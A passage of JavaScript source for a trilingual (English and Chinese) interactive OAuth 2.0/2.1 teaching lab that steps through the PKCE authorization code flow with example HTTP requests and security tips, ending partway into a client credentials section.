/* ═══════════════════════════════════════════════════════════════
   OAUTH 2.0 & 2.1 INTERACTIVE LABS (EN / ZH-HANT / ZH-HANS)
   - Lab 01: Micro-Step Packet Debugger (5 Flows) + Live Web Crypto PKCE Lab
   - Lab 02: OAuth 2.0 vs. 2.1 Security Threat & Defense Matrix (6 Attacks)
   Zero external dependencies · Pure Web Crypto API (SHA-256 + Base64URL)
   ═══════════════════════════════════════════════════════════════ */
(function () {
  'use strict';

  const UI = {
    en: {
      actors: {
        ua: { code: 'USER / BROWSER', name: 'Resource Owner' },
        client: { code: 'CLIENT APP', name: 'App / BFF' },
        as: { code: 'AUTH SERVER', name: 'IdP / AS' },
        rs: { code: 'RESOURCE API', name: 'Protected API' }
      },
      channels: {
        front: 'FRONT-CHANNEL · BROWSER REDIRECT',
        back: 'BACK-CHANNEL · DIRECT TLS',
        local: 'LOCAL CRYPTO / VERIFICATION',
        danger: 'EXPOSED · LEAK / ATTACK VECTOR'
      },
      stepOf: (i, n) => `STEP ${String(i + 1).padStart(2, '0')} / ${String(n).padStart(2, '0')}`,
      play: 'Auto-Play',
      pause: 'Pause',
      reqLabel: 'HTTP REQUEST / WIRE PAYLOAD',
      resLabel: 'RESPONSE / VERIFICATION',
      secPrefix: 'SECURITY CHECK: ',
      pkceValid: (len) => `VALID RFC 7636 (${len} chars · 43–128 unreserved)`,
      pkceInvalid: (len) => `INVALID (${len} chars — must be 43–128 of A-Za-z0-9-._~)`,
      verifyPass: '200 OK · BASE64URL(SHA256(verifier)) === stored_code_challenge · ACCESS TOKEN ISSUED',
      verifyFail: '400 invalid_grant · CHALLENGE MISMATCH — STOLEN CODE REJECTED AT /token',
      tamperBtn: 'Simulate Tampered Verifier',
      restoreBtn: 'Restore Original Verifier',
      vulnStep: 'VULNERABLE STEP',
      o20Label: 'OAUTH 2.0 (RFC 6749 BARE) — HOW THE ATTACK SUCCEEDS',
      o21Label: 'OAUTH 2.1 (DRAFT-17) + RFC 9700 — MANDATED DEFENSE',
      assertLabel: 'MANDATORY WIRE-LEVEL ASSERTION'
    },
    'zh-hant': {
      actors: {
        ua: { code: '使用者 / 瀏覽器', name: '資源擁有者' },
        client: { code: '用戶端應用', name: 'Client / BFF' },
        as: { code: '授權伺服器', name: 'IdP / AS' },
        rs: { code: '資源伺服器', name: '受保護 API' }
      },
      channels: {
        front: '前端通道 · 瀏覽器 302 重導向（可被觀察）',
        back: '後端通道 · 伺服器直連 TLS（私密）',
        local: '本地密碼學運算 / 驗證',
        danger: '高危暴露 · 外洩／攻擊觸發點'
      },
      stepOf: (i, n) => `步驟 ${String(i + 1).padStart(2, '0')} / ${String(n).padStart(2, '0')}`,
      play: '自動播放',
      pause: '暫停',
      reqLabel: 'HTTP 請求／封包內容',
      resLabel: '伺服器回應／驗算步驟',
      secPrefix: '安全關鍵：',
      pkceValid: (len) => `符合 RFC 7636 規範（${len} 字元 · 需 43–128 字元）`,
      pkceInvalid: (len) => `格式無效（${len} 字元 — 需 43–128 個 A-Za-z0-9-._~ 字元）`,
      verifyPass: '200 OK · BASE64URL(SHA256(verifier)) === 儲存的 code_challenge · 核發 Access Token',
      verifyFail: '400 invalid_grant · 雜湊比對失敗 — 遭竊授權碼在 /token 直接被擋下',
      tamperBtn: '模擬竄改 Verifier（攻擊測試）',
      restoreBtn: '還原正確 Verifier',
      vulnStep: '漏洞觸發步驟',
      o20Label: '裸跑 OAUTH 2.0 (RFC 6749) — 攻擊如何得手',
      o21Label: 'OAUTH 2.1 (DRAFT-17) + RFC 9700 — 強制防禦機制',
      assertLabel: '實作必備的協定層驗證條件'
    },
    'zh-hans': {
      actors: {
        ua: { code: '用户 / 浏览器', name: '资源所有者' },
        client: { code: '客户端应用', name: 'Client / BFF' },
        as: { code: '授权服务器', name: 'IdP / AS' },
        rs: { code: '资源服务器', name: '受保护 API' }
      },
      channels: {
        front: '前端通道 · 浏览器 302 重定向（可被观测）',
        back: '后端通道 · 服务器直连 TLS（私密）',
        local: '本地密码学计算 / 校验',
        danger: '高危暴露 · 泄露／攻击触发点'
      },
      stepOf: (i, n) => `步骤 ${String(i + 1).padStart(2, '0')} / ${String(n).padStart(2, '0')}`,
      play: '自动播放',
      pause: '暂停',
      reqLabel: 'HTTP 请求／报文载荷',
      resLabel: '服务端响应／校验步骤',
      secPrefix: '安全要点：',
      pkceValid: (len) => `符合 RFC 7636 规范（${len} 字符 · 需 43–128 字符）`,
      pkceInvalid: (len) => `格式无效（${len} 字符 — 需 43–128 个 A-Za-z0-9-._~ 字符）`,
      verifyPass: '200 OK · BASE64URL(SHA256(verifier)) === 存储的 code_challenge · 签发 Access Token',
      verifyFail: '400 invalid_grant · 哈希比对失败 — 被窃授权码在 /token 被直接拦截',
      tamperBtn: '模拟篡改 Verifier（攻击测试）',
      restoreBtn: '还原正确 Verifier',
      vulnStep: '漏洞触发步骤',
      o20Label: '裸跑 OAUTH 2.0 (RFC 6749) — 攻击如何得手',
      o21Label: 'OAUTH 2.1 (DRAFT-17) + RFC 9700 — 强制防御机制',
      assertLabel: '实现必备的协议层断言条件'
    }
  };

  function getFlows(lang) {
    const isHant = lang === 'zh-hant';
    const isHans = lang === 'zh-hans';
    const t = (en, hant, hans) => (isHant ? hant : isHans ? hans : en);

    return {
      pkce: [
        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 0 · Discovery (RFC 8414) & Optional PAR (RFC 9126)',
            'Step 0 · 自動探索端點 (RFC 8414) 與選用 PAR 預先推送 (RFC 9126)',
            'Step 0 · 自动发现端点 (RFC 8414) 与可选 PAR 预推送 (RFC 9126)'
          ),
          desc: t(
            'Before starting, the Client fetches /.well-known/oauth-authorization-server to discover exact endpoints, supported PKCE methods (S256), and JWKS URI. High-security clients also pre-register request parameters via Back-Channel POST /par so nothing sensitive travels in browser URLs.',
            '流程開始前，用戶端會透過 /.well-known/oauth-authorization-server 讀取授權端點、Token 端點、JWKS 公鑰網址與支援的 S256 方法。高安全場景（如金融 FAPI）還會先經後端通道 POST /par 預先推送請求參數，避免 scope 等資訊暴露在瀏覽器網址列。',
            '流程开始前，客户端会请求 /.well-known/oauth-authorization-server 获取授权端点、Token 端点、JWKS 公钥地址及 S256 支持情况。高安全场景（如金融 FAPI）还会先通过后端通道 POST /par 预推送请求参数，避免敏感参数暴露在浏览器地址栏。'
          ),
          req: `GET /.well-known/oauth-authorization-server HTTP/1.1\nHost: auth.example.com\nAccept: application/json\n\n# Optional PAR (RFC 9126) back-channel push:\nPOST /par HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nclient_id=web_app_42&response_type=code\n&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM\n&code_challenge_method=S256&scope=photos:read`,
          res: `HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\n  "issuer": "https://auth.example.com",\n  "authorization_endpoint": "https://auth.example.com/authorize",\n  "token_endpoint": "https://auth.example.com/token",\n  "jwks_uri": "https://auth.example.com/.well-known/jwks.json",\n  "code_challenge_methods_supported": ["S256"],\n  "authorization_response_iss_parameter_supported": true\n}`,
          sec: t(
            'Never hardcode signing keys; fetch jwks_uri dynamically and verify that code_challenge_methods_supported includes S256.',
            '切勿寫死簽章公鑰；應透過 Discovery 取得 jwks_uri 並確認伺服器支援 S256 與 RFC 9207 的 iss 回傳。',
            '切勿硬编码签名公钥；应通过 Discovery 获取 jwks_uri，并确认服务端支持 S256 与 RFC 9207 的 iss 返回。'
          )
        },
        {
          from: 'client', to: 'client', channel: 'local',
          title: t(
            'Step 1 · Generate Cryptographic state + PKCE code_verifier & code_challenge',
            'Step 1 · 產生密碼學隨機 state 與 PKCE code_verifier／code_challenge',
            'Step 1 · 生成密码学随机 state 与 PKCE code_verifier／code_challenge'
          ),
          desc: t(
            'The Client uses a CSPRNG to generate two single-use secrets: state (binds the callback to this browser session against CSRF) and code_verifier (43–128 chars, >= 256 bits entropy). It hashes code_verifier with SHA-256 and Base64URL-encodes it into code_challenge — keeping code_verifier strictly private.',
            '用戶端使用密碼學安全亂數（CSPRNG）產生兩組一次性秘密：state（將回調綁定至當前瀏覽器工作階段以防 CSRF）與 code_verifier（43–128 字元、至少 256-bit 熵）。接著對 code_verifier 計算 SHA-256 並做 Base64URL 編碼（去除 =）得到 code_challenge；原版 code_verifier 絕對不經瀏覽器送出。',
            '客户端使用密码学安全随机数（CSPRNG）生成两组一次性秘密：state（将回调绑定至当前浏览器会话以防 CSRF）与 code_verifier（43–128 字符、至少 256-bit 熵）。随后对 code_verifier 计算 SHA-256 并执行 Base64URL 编码（去除 =）得到 code_challenge；原始 code_verifier 绝不经浏览器发送。'
          ),
          req: `# Client-side memory / encrypted HttpOnly session:\nstate         = "x8K2mP9qR4vT1zW6nB3cL7"\ncode_verifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"\n\n# One-way hash (RFC 7636 S256):\nsha256_bytes   = SHA-256(ASCII(code_verifier))\ncode_challenge = BASE64URL_NO_PAD(sha256_bytes)\n               = "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"`,
          res: `STORED LOCALLY (NEVER SENT IN /authorize URL):\n• session.oauth_state         = "x8K2mP9qR4vT1zW6nB3cL7"\n• session.pkce_code_verifier  = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"\n• session.expected_issuer     = "https://auth.example.com"\n\nSAFE TO SEND IN FRONT-CHANNEL:\n• code_challenge              = "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"`,
          sec: t(
            'OAuth 2.1 removes the PKCE "plain" method completely. Because SHA-256 is one-way, anyone spying on the browser URL sees code_challenge but cannot reverse it to code_verifier.',
            'OAuth 2.1 已正式移除 PKCE 的 plain 方法，強制使用 S256。由於 SHA-256 具單向性，即便攻擊者攔截瀏覽器網址列中的 code_challenge，也無法反推出 code_verifier。',
            'OAuth 2.1 已正式移除 PKCE 的 plain 方法，强制使用 S256。由于 SHA-256 具有单向性，即便攻击者截获浏览器地址栏中的 code_challenge，也无法反推出 code_verifier。'
          )
        },
        {
          from: 'ua', to: 'as', channel: 'front',
          title: t(
            'Step 2 · Front-Channel 302 Redirect to /authorize',
            'Step 2 · 前端通道 302 重導向至授權伺服器 /authorize',
            'Step 2 · 前端通道 302 重定向至授权服务器 /authorize'
          ),
          desc: t(
            'The Client tells the User-Agent (browser) via HTTP 302 Found to navigate to the Authorization Server. Notice this travels through the browser address bar — anyone with browser history, referrer logs, or OS URI interceptors can observe query parameters, which is why NO secrets or tokens are placed here.',
            '用戶端透過 HTTP 302 Found 指示瀏覽器跳轉至授權伺服器的 /authorize。這條路徑屬於「前端通道（Front-Channel）」，網址列參數可能被瀏覽紀錄、Proxy 或惡意 App 讀取，因此這裡只放公開參數與雜湊後的 code_challenge，絕不放密碼或 Token。',
            '客户端通过 HTTP 302 Found 指示浏览器跳转至授权服务器的 /authorize。这条路径属于「前端通道（Front-Channel）」，URL 参数可能暴露在历史记录、代理或恶意应用中，因此这里只放公开参数与哈希后的 code_challenge，绝不放密钥或 Token。'
          ),
          req: `GET /authorize?\n  response_type=code\n  &client_id=web_app_42\n  &redirect_uri=https%3A%2F%2Fapp.example.com%2Fcb\n  &scope=photos%3Aread\n  &state=x8K2mP9qR4vT1zW6nB3cL7\n  &code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM\n  &code_challenge_method=S256 HTTP/1.1\nHost: auth.example.com`,
          res: `AS PRE-FLIGHT VALIDATION:\n✓ client_id "web_app_42" exists\n✓ redirect_uri matches registered string BYTE-FOR-BYTE\n  (OAuth 2.1 forbids wildcard / substring matching!)\n✓ code_challenge present & method === "S256"\n✓ response_type === "code" ("token" rejected in 2.1)\n→ Render login + consent page directly on auth.example.com`,
          sec: t(
            'If client_id or redirect_uri is invalid, the Authorization Server MUST show an error directly and NEVER redirect — otherwise it becomes an Open Redirector.',
            '若 client_id 或 redirect_uri 驗證失敗，授權伺服器「絕不可」重導向，必須直接顯示錯誤頁，否則會淪為 Open Redirector 釣魚跳板。',
            '若 client_id 或 redirect_uri 校验失败，授权服务器「绝不可」重定向，必须直接展示错误页，否则会沦为 Open Redirector 钓鱼跳板。'
          )
        },
        {
          from: 'ua', to: 'as', channel: 'front',
          title: t(
            'Step 3 · User Authenticates & Approves Consent at Authorization Server',
            'Step 3 · 使用者在授權伺服器登入並同意權限範圍（Consent）',
            'Step 3 · 用户在授权服务器登录并同意授权范围（Consent）'
          ),
          desc: t(
            'The user enters their password, Passkey (WebAuthn), or MFA directly on auth.example.com — NOT on the third-party Client app. Then the Authorization Server shows a consent screen listing exact requested scopes (e.g., "Read your photos"). The Client never touches the user’s primary credentials.',
            '使用者直接在授權伺服器網域（auth.example.com）完成密碼、Passkey 或 MFA 驗證，並於權限確認頁（Consent Screen）點選同意 photos:read。整個過程中，第三方用戶端永遠看不到使用者的帳密。',
            '用户直接在授权服务器域名（auth.example.com）完成密码、Passkey 或 MFA 认证，并在授权确认页（Consent Screen）点击同意 photos:read。整个过程中，第三方客户端永远接触不到用户的账号密码。'
          ),
          req: `POST /authorize/consent HTTP/1.1\nHost: auth.example.com\nCookie: __Host-as_session=eyJ... (HttpOnly; Secure; SameSite=Lax)\nContent-Type: application/x-www-form-urlencoded\n\ncsrftoken=9f2a...&decision=approve&scopes=photos:read`,
          res: `AUTH SERVER INTERNAL BINDING RECORD (TTL: 30–60s):\n{\n  "code": "SplxlOBeZQQYbYS6WxSbIA",\n  "client_id": "web_app_42",\n  "redirect_uri": "https://app.example.com/cb",\n  "code_challenge": "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",\n  "sub": "user_99182",\n  "scope": "photos:read",\n  "used": false,\n  "expires_at": "now + 60s"\n}`,
          sec: t(
            'Native apps (RFC 8252) must open the OS system browser (ASWebAuthenticationSession / Chrome Custom Tabs), NEVER an embedded WebView where the app could keylog passwords.',
            '原生 App（RFC 8252）必須呼叫系統瀏覽器（ASWebAuthenticationSession／Custom Tabs），嚴禁使用內嵌 WebView，否則 App 可側錄密碼且無法共享 SSO Session。',
            '原生 App（RFC 8252）必须调用系统浏览器（ASWebAuthenticationSession／Custom Tabs），严禁使用内嵌 WebView，否则 App 可能窃取密码且无法共享 SSO 会话。'
          )
        },
        {
          from: 'as', to: 'ua', channel: 'front',
          title: t(
            'Step 4 · 302 Callback Delivering Single-Use code + state + iss (RFC 9207)',
            'Step 4 · 302 回調交付一次性授權碼 code、state 與 iss (RFC 9207)',
            'Step 4 · 302 回调交付一次性授权码 code、state 与 iss (RFC 9207)'
          ),
          desc: t(
            'The Authorization Server redirects the browser back to the exact registered redirect_uri with three query parameters: the short-lived, single-use authorization code, the untouched state echoed back, and iss (RFC 9207) identifying which Authorization Server issued this code.',
            '授權伺服器以 302 Found 將瀏覽器重導回精確比對過的 redirect_uri，附帶三個查詢參數：極短效且僅能用一次的授權碼 code、原封不動回傳的 state，以及 RFC 9207 規定的授權伺服器身分識別碼 iss。',
            '授权服务器通过 302 Found 将浏览器重定向回精确匹配的 redirect_uri，携带三个查询参数：极短效且一次性的授权码 code、原样返回的 state，以及 RFC 9207 规定的授权服务器标识 iss。'
          ),
          req: `HTTP/1.1 302 Found\nLocation: https://app.example.com/cb?\n  code=SplxlOBeZQQYbYS6WxSbIA\n  &state=x8K2mP9qR4vT1zW6nB3cL7\n  &iss=https%3A%2F%2Fauth.example.com\nCache-Control: no-store`,
          res: `BROWSER FOLLOWS 302 TO CLIENT:\nGET /cb?code=SplxlOBeZQQYbYS6WxSbIA\n  &state=x8K2mP9qR4vT1zW6nB3cL7\n  &iss=https%3A%2F%2Fauth.example.com HTTP/1.1\nHost: app.example.com\nCookie: __Host-app_session=s%3A...`,
          sec: t(
            'Even if malware intercepts this code from browser history or a hijacked mobile URI scheme, the code is useless without the Client’s secret code_verifier.',
            '即使惡意程式從瀏覽紀錄或劫持的自訂 URL Scheme 偷走這組 code，沒有用戶端私藏的 code_verifier，這張取件單依然換不到任何 Token。',
            '即使恶意程序从历史记录或被劫持的自定义 URL Scheme 偷走这组 code，没有客户端私藏的 code_verifier，依然换不到任何 Token。'
          )
        },
        {
          from: 'client', to: 'client', channel: 'local',
          title: t(
            'Step 5 · Client Validates state (Anti-CSRF) & iss (Anti-Mix-Up)',
            'Step 5 · 用戶端校驗 state（防 CSRF）與 iss（防 Mix-Up 混淆攻擊）',
            'Step 5 · 客户端校验 state（防 CSRF）与 iss（防 Mix-Up 混淆攻击）'
          ),
          desc: t(
            'Before calling /token, the Client compares the callback state against the value stored in the user’s session (defeating Login CSRF) and compares the callback iss against the expected Authorization Server issuer (defeating multi-IdP Mix-Up attacks). Then it deletes state from the session.',
            '在呼叫 /token 前，用戶端必須先比對回調的 state 是否與本地 Session 紀錄完全一致（攔截登入 CSRF），並核對 iss 是否等於最初發起授權的授權伺服器身分（攔截多 IdP Mix-Up 攻擊），通過後立刻銷毀一次性 state。',
            '在调用 /token 之前，客户端必须先校验回调中的 state 是否与本地会话记录完全一致（拦截登录 CSRF），并核对 iss 是否等于最初发起授权的授权服务器标识（拦截多 IdP Mix-Up 攻击），校验通过后立即销毁一次性 state。'
          ),
          req: `# Client callback handler checks:\n1. constantTimeEqual(req.query.state, session.oauth_state)   // ✓ PASS\n2. req.query.iss === session.expected_issuer                 // ✓ PASS\n3. delete session.oauth_state                                // prevent replay`,
          res: `VERIFICATION PASSED:\n• CSRF Check (state):   MATCH ("x8K2mP9qR4vT1zW6nB3cL7")\n• Mix-Up Check (iss):   MATCH ("https://auth.example.com")\n• Ready to redeem code via Back-Channel TLS POST /token`,
          sec: t(
            'Why does iss matter? If your app supports 2+ IdPs and one is compromised, Mix-Up tricks your client into posting an honest IdP’s code to the attacker’s token endpoint. Checking iss kills Mix-Up.',
            '為何需要檢查 iss？若你的服務串接多個 IdP 且其中一個遭入侵，Mix-Up 攻擊會誘騙用戶端把「誠實 IdP」發出的 code 送往「惡意 IdP」的 /token 端點；強制比對 iss 可徹底阻斷。',
            '为什么必须校验 iss？如果应用接入多个 IdP 且其中一个被攻破，Mix-Up 攻击会诱骗客户端把「诚实 IdP」签发的 code 发送到「恶意 IdP」的 /token 端点；强制核对 iss 可彻底阻断。'
          )
        },
        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 6 · Back-Channel TLS POST /token (+ code_verifier + Client Auth)',
            'Step 6 · 後端通道 TLS 直連 POST /token（附 code_verifier 與用戶端認證）',
            'Step 6 · 后端通道 TLS 直连 POST /token（附 code_verifier 与客户端认证）'
          ),
          desc: t(
            'Now the Client talks directly to the Authorization Server over server-to-server TLS (Back-Channel — invisible to the browser!). It sends grant_type=authorization_code, code, and the raw code_verifier. Confidential clients also authenticate via HTTP Basic, private_key_jwt (RFC 7523), or mTLS (RFC 8705). Note: OAuth 2.1 drops redirect_uri from this POST!',
            '用戶端改走「後端通道（Back-Channel）」直連授權伺服器（瀏覽器完全不可見），以 POST /token 送出 grant_type=authorization_code、code 與明文 code_verifier。機密型用戶端需附上認證（如 private_key_jwt、mTLS 或 Basic）。注意：OAuth 2.1 新版已從 /token 請求中移除冗餘的 redirect_uri（對相容 2.0 伺服器時仍可附帶）。',
            '客户端转由「后端通道（Back-Channel）」直连授权服务器（浏览器完全不可见），通过 POST /token 提交 grant_type=authorization_code、code 与明文 code_verifier。机密客户端同时携带身份认证（如 private_key_jwt、mTLS 或 Basic）。注意：OAuth 2.1 已从 /token 请求中移除冗余的 redirect_uri（兼容 2.0 服务端时仍可携带）。'
          ),
          req: `POST /token HTTP/1.1\nHost: auth.example.com\nContent-Type: application/x-www-form-urlencoded\nAuthorization: Basic d2ViX2FwcF80MjpzZWNyZXQ=\n# (Or client_assertion_type=...jwt-bearer for private_key_jwt)\n\ngrant_type=authorization_code\n&code=SplxlOBeZQQYbYS6WxSbIA\n&code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk`,
          res: `# OAuth 2.0 vs 2.1 subtle wire detail:\n• OAuth 2.0 (RFC 6749): required redirect_uri here if sent in /authorize\n• OAuth 2.1 (draft-17): removed redirect_uri from /token because\n  mandatory PKCE already cryptographically binds the code!\n• Dual-mode AS must still accept & verify redirect_uri for 2.0 clients.`,
          sec: t(
            'Confidential clients should prefer asymmetric private_key_jwt or mTLS over shared client_secret strings so no reusable static password crosses the wire.',
            '機密型用戶端建議優先採用非對稱簽章 private_key_jwt 或雙向 TLS（mTLS），避免靜態 client_secret 在網路或設定檔外洩。',
            '机密客户端建议优先采用非对称签名 private_key_jwt 或双向 TLS（mTLS），避免静态 client_secret 在网络或配置中泄露。'
          )
        },
        {
          from: 'as', to: 'client', channel: 'back',
          title: t(
            'Step 7 · AS Recomputes SHA-256(code_verifier), Burns code & Mints Tokens',
            'Step 7 · 授權伺服器重算 SHA-256(code_verifier)、立刻作廢 code 並核發 Token',
            'Step 7 · 授权服务器重算 SHA-256(code_verifier)、立即作废 code 并签发 Token'
          ),
          desc: t(
            'The Authorization Server verifies the code has not expired or been used, hashes the incoming code_verifier with SHA-256 + Base64URL, constant-time compares it against the stored code_challenge, immediately marks the code as burned (single-use!), and returns access_token (+ optional refresh_token).',
            '授權伺服器檢查 code 尚未過期且未使用，將收到的 code_verifier 執行 SHA-256 + Base64URL 後，以常數時間比對（constant-time compare）原儲存的 code_challenge；驗證成功後立刻標記 code 永久失效，並核發短效 access_token（與可選 refresh_token）。',
            '授权服务器确认 code 未过期且未被使用，对收到的 code_verifier 计算 SHA-256 + Base64URL，并以常量时间比对（constant-time compare）原存储的 code_challenge；校验通过后立即作废 code，签发短效 access_token（及可选 refresh_token）。'
          ),
          req: `# Auth Server Cryptographic Check:\ncomputed = BASE64URL(SHA256(ASCII(req.code_verifier)))\nif (!timingSafeEqual(computed, record.code_challenge)) -> 400 invalid_grant\nif (record.used) -> REVOKE ALL ISSUED TOKENS FOR THIS CODE! (RFC 6749 §4.1.2)\nmarkCodeUsed(record.code) // atomic single-use`,
          res: `HTTP/1.1 200 OK\nContent-Type: application/json\nCache-Control: no-store\n\n{\n  "access_token": "eyJhbGciOiJFUzI1NiIsImtpZCI6IjIwMjYtMTEifQ...",\n  "token_type": "Bearer",\n  "expires_in": 900,\n  "refresh_token": "rt_v1_9a8f7c6e5d4b3a2918",\n  "scope": "photos:read"\n}`,
          sec: t(
            'If an already-used authorization code is presented a second time, RFC 9700 & OAuth 2.1 require the server to revoke previously issued tokens tied to that code!',
            '若同一組已使用過的授權碼遭到第二次重送，依 RFC 9700 與 OAuth 2.1，伺服器應主動撤銷由該授權碼先前核發的所有 Token！',
            '若同一组已使用过的授权码被第二次重放，依据 RFC 9700 与 OAuth 2.1，服务端应主动撤销此前由该授权码签发的所有 Token！'
          )
        },
        {
          from: 'client', to: 'rs', channel: 'back',
          title: t(
            'Step 8 · Call Resource Server (Bearer vs. DPoP) & Validate Token (JWT vs. Introspect)',
            'Step 8 · 攜帶 Token 呼叫資源伺服器（Bearer / DPoP）與驗票（JWT / Introspect）',
            'Step 8 · 携带 Token 调用资源服务器（Bearer / DPoP）与验票（JWT / Introspect）'
          ),
          desc: t(
            'The Client calls the API with Authorization: Bearer <token> (NEVER in ?access_token= query strings — banned in OAuth 2.1!). For proof-of-possession, DPoP (RFC 9449) adds a freshly signed per-request JWT proof header. The Resource Server validates either locally via JWKS (if JWT) or via POST /introspect (RFC 7662, if opaque).',
            '用戶端於 HTTP Header 附上 Authorization: Bearer <token> 呼叫 API（OAuth 2.1 嚴格禁止把 Token 放進網址 ?access_token=）。若啟用 DPoP（RFC 9449），還會附上以用戶端私鑰針對該次 HTTP 方法與 URI 現簽的 DPoP Proof。資源伺服器依 Token 型態選擇：自包含 JWT 就地以 JWKS 驗章並檢查 iss/aud/exp/scope，不透明 Token 則向 AS 呼叫 RFC 7662 /introspect。',
            '客户端在 HTTP Header 中附带 Authorization: Bearer <token> 调用 API（OAuth 2.1 严禁将 Token 放进 URL ?access_token=）。若启用 DPoP（RFC 9449），还会附带使用客户端私钥针对当前 HTTP 方法与 URI 现签的 DPoP Proof。资源服务器按类型校验：自包含 JWT 通过 JWKS 本地验签并检查 iss/aud/exp/scope，不透明 Token 则调用 RFC 7662 /introspect。'
          ),
          req: `GET /v1/photos HTTP/1.1\nHost: api.example.com\nAuthorization: DPoP eyJhbGciOiJFUzI1NiJ9...\nDPoP: eyJ0eXAiOiJkcG9wK2p3dCIsImFsZyI6IkVTMjU2Iiwiamt3Ijp7...}\n# DPoP proof claims: { htm: "GET", htu: "https://api.example.com/v1/photos",\n#   ath: BASE64URL(SHA256(access_token)), iat: ..., jti: ... }`,
          res: `RESOURCE SERVER VALIDATION (RFC 9068 / RFC 9449):\n1. Verify JWT signature via cached JWKS (pin alg, reject "none"!)\n2. Check iss === "https://auth.example.com"\n3. Check aud includes "https://api.example.com"\n4. Check exp > now && nbf <= now\n5. Check scope contains "photos:read"\n6. If DPoP: check cnf.jkt === thumbprint(DPoP.jwk)\n→ HTTP/1.1 200 OK  { "photos": [...] }`,
          sec: t(
            'A stolen Bearer token works for anyone who holds it ("like cash"). A DPoP or mTLS sender-constrained token is useless without the Client’s private key!',
            '傳統 Bearer Token 如現金「認票不認人」，被偷就能直接盜用；DPoP（RFC 9449）或 mTLS（RFC 8705）把 Token 綁定用戶端私鑰，偷走 Token 沒有私鑰也無法呼叫 API！',
            '传统 Bearer Token 如现金「认票不认人」，被窃即可盗用；DPoP（RFC 9449）或 mTLS（RFC 8705）将 Token 绑定客户端私钥，窃取 Token 没有私钥也无法调用 API！'
          )
        },
        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 9 · Access Token Expires → Refresh Token Rotation (OAuth 2.1 Public-Client Rule)',
            'Step 9 · Access Token 過期 → Refresh Token 輪換與重放偵測（OAuth 2.1 強制規則）',
            'Step 9 · Access Token 过期 → Refresh Token 轮换与重放检测（OAuth 2.1 强制规则）'
          ),
          desc: t(
            'When the 15-minute access_token expires (API returns 401), the Client calls POST /token with grant_type=refresh_token. Under OAuth 2.1, public clients MUST receive either sender-constrained refresh tokens (DPoP/mTLS) OR one-time-use rotated refresh tokens where replaying an old token revokes the entire token family!',
            '當 15 分鐘短效 access_token 過期（API 回傳 401）時，用戶端以 grant_type=refresh_token 換發新票。OAuth 2.1 強制規定：公開型用戶端的 Refresh Token 必須二選一——「綁定發送者（DPoP／mTLS）」或「一次性輪換（Rotation + Reuse Detection）」，每次刷新立刻作廢舊 RT 並發新 RT，若偵測到舊 RT 被重送，整個 Token 家族立即全部撤銷！',
            '当 15 分钟短效 access_token 过期（API 返回 401）时，客户端用 grant_type=refresh_token 换发新令牌。OAuth 2.1 强制要求：公开客户端的 Refresh Token 必须二选一——「发送者绑定（DPoP／mTLS）」或「一次性轮换（Rotation + Reuse Detection）」，每次刷新立即作废旧 RT 并签发新 RT，一旦检测到旧 RT 被重放，整个令牌家族立即全员吊销！'
          ),
          req: `POST /token HTTP/1.1\nHost: auth.example.com\nContent-Type: application/x-www-form-urlencoded\n\ngrant_type=refresh_token\n&refresh_token=rt_v1_9a8f7c6e5d4b3a2918\n&client_id=spa_public_01`,
          res: `HTTP/1.1 200 OK\nCache-Control: no-store\n\n{\n  "access_token": "eyJhbGciOiJFUzI1NiJ9... (NEW 15m TTL)",\n  "token_type": "Bearer",\n  "expires_in": 900,\n  "refresh_token": "rt_v2_4c1e9b0a772f6110"  // RT_v1 IMMEDIATELY INVALIDATED!\n}`,
          sec: t(
            'RFC 10017 also requires absolute maximum lifetimes and idle timeouts for browser-based refresh tokens so no browser session lives forever.',
            'RFC 10017（2026 年 8 月）同時要求瀏覽器端 Refresh Token 必須設定「絕對最長存活時間」與「閒置逾時」，避免瀏覽器工作階段無限續命。',
            'RFC 10017（2026 年 8 月）同时要求浏览器端 Refresh Token 必须设置「绝对最长有效期」与「空闲超时」，防止浏览器会话无限续期。'
          )
        }
      ],
      m2m: [
        {
          from: 'client', to: 'client', channel: 'local',
          title: t(
            'Step 1 · Prepare Service Credentials (Zero Human User Involved)',
            'Step 1 · 準備微服務憑證（完全無人類使用者介入）',
            'Step 1 · 准备微服务凭据（完全无人类用户介入）'
          ),
          desc: t(
            'Client Credentials Grant (OAuth 2.1 §4.2) is strictly for machine-to-machine (M2M) workloads — backend cron jobs, microservices, or CI pipelines acting on their own authority rather than on behalf of a user. There is NO /authorize endpoint, NO browser, and NO PKCE.',
            'Client Credentials 授權（OAuth 2.1 §4.2）專用於機器對機器（M2M）背景任務、微服務或 CI 管線。此時用戶端代表「自己」而非某位人類使用者，因此沒有 /authorize、沒有瀏覽器重導向，也不需要 PKCE。',
            'Client Credentials 授权（OAuth 2.1 §4.2）专用于机器对机器（M2M）后台任务、微服务或 CI 流水线。客户端代表「自身」而非某位人类用户，因此没有 /authorize、没有浏览器重定向，也不需要 PKCE。'
          ),
          req: `# Preferred M2M client auth (private_key_jwt, RFC 7523):\nclient_assertion = SIGN_ES256(service_private_key, {\n  "iss": "billing-worker-01",\n  "sub": "billing-worker-01",\n  "aud": "https://auth.example.com/token",\n  "jti": "unique-uuid-8f12",\n  "exp": now + 60\n})`,
          res: `CLIENT TYPE REQUIREMENT:\n• MUST be a Confidential Client.\n• Public clients (SPAs, mobile binaries) MUST NEVER use\n  Client Credentials because secrets cannot be kept safe there.`,
          sec: t(
            'Never embed a Client Credentials secret in frontend JS or a mobile app — anyone can extract it and impersonate your service globally.',
            '絕對不可將 Client Credentials 密鑰寫進前端 JS 或手機 App，否則任何人反編譯都能冒充你的後端服務。',
            '绝对不可将 Client Credentials 密钥写入前端 JS 或移动 App，否则任何人反编译都能冒充你的后端服务。'
          )
        },
